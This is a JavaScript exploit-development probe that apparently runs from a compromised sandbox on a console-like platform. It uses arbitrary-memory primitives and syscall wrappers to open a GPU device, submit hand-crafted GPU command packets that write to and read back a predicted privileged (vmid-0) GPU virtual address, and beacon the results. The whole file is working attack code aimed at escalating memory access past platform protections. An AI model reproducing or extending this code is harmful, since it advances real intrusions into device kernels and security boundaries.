// probe308 — first GPU memory write + readback, no config-register writes.
// Stream 1 (frame): 4-dword NOP absorbs the forced dw3, then a 7-dword
// WRITE_DATA (count=5) writes 3 dwords to a vmid-0 GPU VA:
//   {0xc0053700, ctrl=0x80000800, addr_lo, addr_hi, deadbeef, cafebabe, forced}
// Stream 2 (frame): COPY_DATA memory->register reads the same VA into 0x226e,
// then ioctl 0x40108129 exposes it.
//   pt=0xdeadbeef -> GPU memory write AND memory read work, and the VA is right
//   pt=default 0xff00000 -> neither copy executed (encoding/VA/gate problem)
//   console/renderer death -> the VA is wrong (GPU fault)
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const VA_LO = 0x00364000, VA_HI = 0x000000f8; // 0xf800364000 (vmid-0 prediction)
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let wfr = -2, closer = -2, rfr = -2, rd = -2, pt = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function write_frame() {
  zero(F);
  // dw0..3: 4-dword NOP (0xc0021000), absorbs forced dw3
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  // dw4..10: WRITE_DATA count=5 (7 dwords)
  write32(F + 0x04, 0xc0053700);
  write32(F + 0x08, 0x80000800);
  write32(F + 0x0c, VA_LO);
  write32(F + 0x10, VA_HI);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0xcafebabe);
  write32(F + 0x1c, 0x00000000); // forced -> 0x01000000, third data dword
}
function read_frame() {
  zero(F);
  // dw0..3: NOP,NOP,NOP(1) absorbs forced dw3
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
  // dw4..10: COPY_DATA count=4 (6 dwords), memory src -> register dst
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100100); // src_sel=1 (memory), dst_sel=0 (register), confirm
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000); // forced dst_hi, ignored for register dst
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  write_frame();
  const calls = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'write' },
                 { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  read_frame();
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  wfr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  closer = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  rfr = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  rd = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  pt = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P308', `fd=${fd}|write=${wfr}|close=${closer}|copy=${rfr}|read=${rd}|pt=${h(pt)}|e${e}`);
}
